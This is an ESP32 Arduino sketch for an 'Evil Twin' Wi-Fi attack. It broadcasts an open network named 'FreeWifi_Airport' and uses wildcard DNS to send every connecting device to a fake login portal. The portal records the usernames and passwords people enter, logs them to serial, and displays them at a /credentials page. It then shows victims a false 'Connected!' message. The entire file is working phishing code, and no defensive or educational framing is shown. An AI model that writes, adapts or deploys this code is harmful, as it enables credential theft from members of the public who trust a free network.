#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>

const char* ssid = "FreeWifi_Airport";
const byte DNS_PORT = 53;
DNSServer dnsServer;
WebServer server(80);

String capturedCredentials = "";

const char* portalPage = R"(
<!DOCTYPE html>
<html>
<head>
    <title>Free WiFi</title>
    <meta name='viewport' content='width=device-width, initial-scale=1'>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        body { font-family:Arial; background:linear-gradient(135deg,#1a1a2e,#0f3460); 
               min-height:100vh; display:flex; align-items:center; justify-content:center; }
        .box { background:white; padding:40px; border-radius:15px; width:340px; text-align:center;
               box-shadow:0 20px 60px rgba(0,0,0,0.3); }
        h2 { color:#1a1a2e; margin-bottom:5px; }
        p { color:#666; font-size:13px; margin-bottom:20px; }
        input { width:100%; padding:12px; margin:8px 0; border:2px solid #e0e0e0; 
                border-radius:8px; font-size:14px; outline:none; }
        button { width:100%; padding:13px; background:linear-gradient(135deg,#0f3460,#16213e);
                 color:white; border:none; border-radius:8px; font-size:16px; 
                 font-weight:bold; cursor:pointer; margin-top:10px; }
    </style>
</head>
<body>
    <div class='box'>
        <h2>📶 Free WiFi</h2>
        <p>Enter your credentials to connect</p>
        <form action='/login' method='POST'>
            <input type='text' name='username' placeholder='Username' required>
            <input type='password' name='password' placeholder='Password' required>
            <button type='submit'>Connect</button>
        </form>
    </div>
</body>
</html>
)";

const char* successPage = R"(
<!DOCTYPE html>
<html>
<head>
    <title>Connected</title>
    <style>
        body { font-family:Arial; text-align:center; margin-top:100px; 
               background:linear-gradient(135deg,#1a1a2e,#0f3460); color:white; }
        .box { background:white; color:#333; padding:40px; border-radius:15px; 
               width:300px; margin:auto; }
    </style>
</head>
<body>
    <div class='box'>
        <h2>✅ Connected!</h2>
        <p>You are now connected to Free WiFi</p>
        <p>Enjoy your browsing!</p>
    </div>
</body>
</html>
)";

void handleRoot() {
    server.send(200, "text/html", portalPage);
}

void handleLogin() {
    if (server.hasArg("username") && server.hasArg("password")) {
        String user = server.arg("username");
        String pass = server.arg("password");
        capturedCredentials += "User: " + user + " | Pass: " + pass + "\n";
        Serial.println("=== CAPTURED CREDENTIALS ===");
        Serial.println("Username: " + user);
        Serial.println("Password: " + pass);
        Serial.println("============================");
    }
    server.send(200, "text/html", successPage);
}

void handleCredentials() {
    if (capturedCredentials.isEmpty()) {
        server.send(200, "text/plain", "No credentials captured yet.");
    } else {
        server.send(200, "text/plain", capturedCredentials);
    }
}

void setup() {
    Serial.begin(115200);
    
    WiFi.mode(WIFI_AP);
    WiFi.softAP(ssid, "", 6);
    
    Serial.println("Evil Twin AP Started!");
    Serial.print("SSID: ");
    Serial.println(ssid);
    Serial.print("IP: ");
    Serial.println(WiFi.softAPIP());
    
    dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());
    
    server.on("/", handleRoot);
    server.on("/login", HTTP_POST, handleLogin);
    server.on("/credentials", handleCredentials);
    server.onNotFound(handleRoot);
    
    server.begin();
    Serial.println("Server started!");
    Serial.println("View captured credentials at: http://192.168.4.1/credentials");
}

void loop() {
    dnsServer.processNextRequest();
    server.handleClient();
}
